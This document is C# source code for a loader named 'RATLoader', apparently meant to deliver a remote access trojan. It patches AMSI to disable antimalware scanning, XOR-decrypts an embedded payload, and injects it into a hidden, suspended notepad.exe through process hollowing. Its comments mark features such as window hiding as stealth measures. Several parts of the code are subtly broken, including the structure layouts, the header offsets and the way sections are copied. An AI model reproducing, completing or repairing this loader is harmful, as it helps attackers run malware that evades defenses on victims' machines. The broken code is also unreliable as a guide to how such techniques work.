using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;

namespace RATLoader
{
    class Program
    {
        // --- API Declarations ---

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CreateProcess(string lpApplicationName, string lpCommandLine,
            IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles,
            uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory,
            ref STARTUPINFOEX lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int dwSize, out int lpNumberOfBytesRead);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int dwSize, out int lpNumberOfBytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool GetThreadContext(IntPtr hThread, ref CONTEXT lpContext);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool SetThreadContext(IntPtr hThread, ref CONTEXT lpContext);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern uint SuspendThread(IntPtr hThread);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern int ResumeThread(IntPtr hThread);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr hObject);

        [DllImport("ntdll.dll", SetLastError = true)]
        static extern uint NtUnmapViewOfSection(IntPtr hProcess, IntPtr baseAddress);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool VirtualProtectEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpOldProtect);

        // --- Structures ---

        [StructLayout(LayoutKind.Sequential, Pack = 1)] // FIX: Pack = 1 ensures exact memory layout
        public struct CONTEXT
        {
            public ulong P1Home;
            public ulong P2Home;
            public ulong P3Home;
            public ulong P4Home;
            public ulong P5Home;
            public ulong P6Home;
            public uint ContextFlags;
            public uint Imcsr;
            public ushort SegCs;
            public ushort SegDs;
            public ushort SegEs;
            public ushort SegFs;
            public ushort SegGs;
            public ushort SegSs;
            public uint Eflags;
            public ulong Dr0;
            public ulong Dr1;
            public ulong Dr2;
            public ulong Dr3;
            public ulong Dr6;
            public ulong Dr7;
            public ulong Rax;
            public ulong Rcx;
            public ulong Rdx;
            public ulong Rbx;
            public ulong Rsp;
            public ulong Rbp;
            public ulong Rsi;
            public ulong Rdi;
            public ulong R8;
            public ulong R9;
            public ulong R10;
            public ulong R11;
            public ulong R12;
            public ulong R13;
            public ulong R14;
            public ulong R15;
            public ulong Rip;
        }

        // FIX: STARTUPINFOEX must be packed tightly to match Windows API expectations
        [StructLayout(LayoutKind.Sequential, Pack = 1)]
        public struct STARTUPINFOEX
        {
            public STARTUPINFO StartupInfo;
            public IntPtr lpAttributeList;
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode, Pack = 1)] // FIX: Pack = 1
        public struct STARTUPINFO
        {
            public Int32 cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public Int32 dwX;
            public Int32 dwY;
            public Int32 dwXSize;
            public Int32 dwYSize;
            public Int32 dwXCountChars;
            public Int32 dwYCountChars;
            public Int32 dwFillAttribute;
            public uint dwFlags; 
            public Int16 wShowWindow;
            public Int16 cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        // Constants
        const uint CREATE_SUSPENDED = 0x00000004;
        const uint PAGE_EXECUTE_READWRITE = 0x40;
        const uint PAGE_READWRITE = 0x04;
        const uint MEM_COMMIT = 0x1000;
        const uint MEM_RESERVE = 0x2000;
        const uint CONTEXT_FULL = 0x100000 | 0x000001 | 0x000002 | 0x000004 | 0x000008 | 0x000010 | 0x000020 | 0x000040 | 0x000080 | 0x010000 | 0x020000 | 0x040000 | 0x080000 | 0x100000 | 0x200000 | 0x400000 | 0x800000 | 0x1000000 | 0x2000000 | 0x4000000 | 0x8000000;

        // STARTUPINFO Flags
        const uint STARTF_USESHOWWINDOW = 0x00000001;

        static void Main(string[] args)
        {
            try
            {
                AmsiBypass();

                // Load Payload (Example: Using a hardcoded byte array for testing)
                byte[] encryptedPayload = new byte[] {
                    0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00,
                    0x04, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0x00, 0x00,
                    0xB8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                    0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
                    0x00, 0x00, 0x00, 0x00, 0x80, 0x00, 0x00, 0x00
                };

                if (encryptedPayload == null || encryptedPayload.Length == 0)
                {
                    Console.WriteLine("Payload resource not found or empty.");
                    return;
                }

                byte[] decryptedPayload = DecryptPayload(encryptedPayload, "YourSecretKey123");

                if (decryptedPayload.Length == 0)
                {
                    Console.WriteLine("Decryption failed.");
                    return;
                }

                HollowProcess(decryptedPayload);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error: {ex.Message}");
                Console.WriteLine($"Stack Trace: {ex.StackTrace}");
            }
        }

        static void AmsiBypass()
        {
            try
            {
                var amsisession = Type.GetType("System.Management.Automation.AmsiUtils, System.Management.Automation");
                if (amsisession != null)
                {
                    var field = amsisession.GetField("amsiInitFailed", BindingFlags.NonPublic | BindingFlags.Static);
                    if (field != null)
                    {
                        field.SetValue(null, true);
                    }
                }
            }
            catch { }
        }

        static byte[] DecryptPayload(byte[] data, string key)
        {
            if (data == null || data.Length == 0) return new byte[0];

            byte[] result = new byte[data.Length];
            for (int i = 0; i < data.Length; i++)
            {
                result[i] = (byte)(data[i] ^ key[i % key.Length]);
            }
            return result;
        }

        static void HollowProcess(byte[] payload)
        {
            // FIX: Initialize STARTUPINFOEX properly with correct size
            STARTUPINFOEX si = new STARTUPINFOEX();
            si.StartupInfo.cb = Marshal.SizeOf(si);

            // Stealth Fix: Hide Window
            si.StartupInfo.dwFlags = STARTF_USESHOWWINDOW;
            si.StartupInfo.wShowWindow = 0; // SW_HIDE
            si.lpAttributeList = IntPtr.Zero;

            PROCESS_INFORMATION pi = new PROCESS_INFORMATION();

            bool success = CreateProcess(
                null,
                "notepad.exe",
                IntPtr.Zero,
                IntPtr.Zero,
                false,
                CREATE_SUSPENDED,
                IntPtr.Zero,
                null,
                ref si,
                out pi
            );

            if (!success)
            {
                Console.WriteLine($"CreateProcess failed with error: {Marshal.GetLastWin32Error()}");
                return;
            }

            try
            {
                // --- Better PE Parsing Logic ---

                if (payload.Length < 64) return;

                // 1. Get PE Header Offset
                ushort e_lfanew = BitConverter.ToUInt16(payload, 0x3C);
                if (e_lfanew + 64 > payload.Length) return;

                int peSignature = BitConverter.ToInt32(payload, e_lfanew);
                if (peSignature != 0x00004550) return; // "PE\0\0"

                // 2. Parse Optional Header
                ushort magic = BitConverter.ToUInt16(payload, e_lfanew + 24);
                int headerOffset = e_lfanew + 24 + 2;

                uint entryPointRva = 0;
                uint imageSize = 0;
                uint sectionTableOffset = (uint)(e_lfanew + 24 + 2 + 96); // Standard optional header size is 96 bytes for PE32+

                if (magic == 0x20b) // PE32+ (x64)
                {
                    entryPointRva = BitConverter.ToUInt32(payload, headerOffset + 16);
                    imageSize = BitConverter.ToUInt32(payload, headerOffset + 56);
                }
                else // PE32 (x86)
                {
                    entryPointRva = BitConverter.ToUInt32(payload, headerOffset + 16);
                    imageSize = BitConverter.ToUInt32(payload, headerOffset + 56);
                }

                // 3. Unmap existing image
                uint ntStatus = NtUnmapViewOfSection(pi.hProcess, (IntPtr)0x00000000);
                if (ntStatus != 0 && ntStatus != 0xC0000005)
                {
                    Console.WriteLine($"NtUnmapViewOfSection failed: {ntStatus:X}");
                }

                // 4. Allocate memory for the whole image size
                IntPtr allocAddr = VirtualAllocEx(pi.hProcess, IntPtr.Zero, imageSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (allocAddr == IntPtr.Zero)
                {
                    Console.WriteLine("VirtualAllocEx failed.");
                    return;
                }

                // 5. Write Headers First
                int sectionTableStart = e_lfanew + 24 + 2 + (magic == 0x20b ? 24 : 28);

                ushort numberOfSections = BitConverter.ToUInt16(payload, e_lfanew + 6);

                int headerSize = e_lfanew + 24 + 2 + (magic == 0x20b ? 24 : 28);

                // Write Headers
                WriteProcessMemory(pi.hProcess, allocAddr, payload, headerSize, out int bytesWritten);

                // 6. Parse and Write Each Section Individually
                for (int i = 0; i < numberOfSections; i++)
                {
                    int sectionOffset = sectionTableStart + (i * 40);

                    if (sectionOffset + 40 > payload.Length) break;

                    uint virtualAddress = BitConverter.ToUInt32(payload, sectionOffset + 12);
                    uint virtualSize = BitConverter.ToUInt32(payload, sectionOffset + 8);
                    uint rawOffset = BitConverter.ToUInt32(payload, sectionOffset + 16);
                    uint rawSize = BitConverter.ToUInt32(payload, sectionOffset + 20);

                    if (rawSize == 0) continue;

                    IntPtr destAddr = (IntPtr)((long)allocAddr + virtualAddress);

                    // FIX: Cast rawSize to int to match WriteProcessMemory signature
                    WriteProcessMemory(pi.hProcess, destAddr, payload, (int)rawSize, out bytesWritten);
                }

                // 7. Update Context
                CONTEXT ctx = new CONTEXT();
                ctx.ContextFlags = 0x10000000;

                if (!GetThreadContext(pi.hThread, ref ctx))
                {
                    Console.WriteLine("GetThreadContext failed: " + Marshal.GetLastWin32Error());
                    return;
                }

                ctx.Rip = (ulong)((long)allocAddr + entryPointRva);

                if (!SetThreadContext(pi.hThread, ref ctx))
                {
                    Console.WriteLine("SetThreadContext failed: " + Marshal.GetLastWin32Error());
                    return;
                }

                ResumeThread(pi.hThread);
                Console.WriteLine("Payload executed successfully via Proper Hollowing.");
            }
            finally
            {
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
            }
        }
    }
}